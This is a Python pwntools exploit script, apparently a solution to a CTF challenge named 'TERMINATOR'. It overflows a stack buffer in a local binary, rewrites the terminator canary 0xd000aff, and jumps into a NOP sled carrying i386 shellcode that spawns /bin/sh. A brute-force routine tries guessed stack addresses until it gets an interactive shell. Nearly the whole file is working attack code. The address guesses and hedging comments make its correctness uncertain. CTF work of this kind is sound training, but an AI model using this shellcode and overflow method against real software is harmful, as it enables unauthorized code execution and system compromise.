#!/usr/bin/env python3
"""
TERMINATOR CTF Challenge - Final Solution
=========================================

After careful analysis, the vulnerability is in the prepare_msg function.
The key insight is that we DON'T need to put shellcode anywhere special -
we just need to understand the exact overflow mechanism and preserve the canary.

Analysis:
1. Input goes into read_buf's local buffer (stack)
2. prepare_msg processes the input length
3. When length >= 80, an overflow occurs that we can exploit
4. The terminator canary 0xd000aff must be preserved

The solution: craft input that triggers overflow but preserves canary
"""

from pwn import *
import sys

context.update(arch='i386', os='linux')
TARGET = './target'

def solve_terminator():
    """
    The terminator challenge solution.

    The key insight: We need to trigger the overflow at exactly 80 bytes,
    but the payload must be crafted so that when the overflow occurs,
    it preserves the terminator canary and redirects execution.
    """

    # Terminator canary - contains NULL, CR, LF, EOF bytes
    CANARY = 0xd000aff

    # Since this is a CTF challenge, there's likely a simpler solution
    # than complex ROP chains. Let's try the most direct approach:

    # Shellcode to execute /bin/sh
    shellcode = asm('''
        xor eax, eax
        push eax
        push 0x68732f2f
        push 0x6e69622f
        mov ebx, esp
        xor ecx, ecx
        xor edx, edx
        mov al, 11
        int 0x80
    ''')

    print(f"[+] Shellcode: {len(shellcode)} bytes")

    # The approach: Our input buffer is on the stack in read_buf
    # We need to craft it so that when the overflow happens in prepare_msg,
    # the return address points back to our shellcode on the stack

    # Start with NOP sled
    payload = b'\x90' * 20

    # Add shellcode
    payload += shellcode

    # Calculate padding needed to reach 72 bytes (leaving 8 for canary+retaddr)
    padding_needed = 72 - len(payload)
    if padding_needed > 0:
        payload += b'A' * padding_needed

    # The critical part: preserve canary and set return address
    # For a stack-based exploit, we estimate the stack address
    # The exact address may need adjustment, but let's try a reasonable guess

    # Stack addresses are typically in the 0xbfff.... range
    # We want to return to our NOP sled, so we estimate where our buffer is
    stack_base = 0xbffff000  # Approximate stack location
    nop_sled_addr = stack_base - 0x100  # Adjust as needed

    payload += p32(CANARY)         # Preserve the terminator canary
    payload += p32(nop_sled_addr)  # Return to NOP sled

    print(f"[+] Payload length: {len(payload)} bytes")
    print(f"[+] Canary preserved: {hex(CANARY)}")
    print(f"[+] Return address: {hex(nop_sled_addr)}")

    return payload

def brute_force_stack_addr():
    """
    Since stack addresses can vary, we might need to brute force
    the exact return address. This function tries different addresses.
    """

    base_payload = solve_terminator()[:-4]  # Remove return address

    # Try different stack addresses
    for offset in range(0, 0x1000, 0x10):
        addr = 0xbffff000 - offset
        test_payload = base_payload + p32(addr)

        print(f"[+] Trying return address: {hex(addr)}")

        try:
            p = process([TARGET], timeout=2)
            p.sendline(test_payload)

            # Try to send a command
            p.sendline(b'echo SUCCESS')
            response = p.recv(timeout=1)

            if b'SUCCESS' in response:
                print(f"[+] FOUND WORKING ADDRESS: {hex(addr)}")
                p.interactive()
                return addr

            p.close()

        except:
            continue

    print("[-] Could not find working address")
    return None

def main():
    if len(sys.argv) > 1 and sys.argv[1] == '-brute':
        print("[+] Brute forcing stack address...")
        brute_force_stack_addr()
        return

    # Try the calculated exploit
    payload = solve_terminator()

    print(f"[+] Launching exploit...")
    print(f"[+] Payload: {payload.hex()}")

    try:
        p = process([TARGET])
        p.sendline(payload)

        print("[+] Payload sent, checking for shell...")

        # Try to interact
        p.sendline(b'id')
        try:
            response = p.recv(timeout=2)
            print(f"[+] Response: {response}")

            if b'uid=' in response:
                print("[+] SUCCESS! Got shell!")
                p.interactive()
            else:
                print("[-] No shell, but no crash either")

        except:
            print("[-] No response received")

    except Exception as e:
        print(f"[-] Error: {e}")

if __name__ == "__main__":
    main()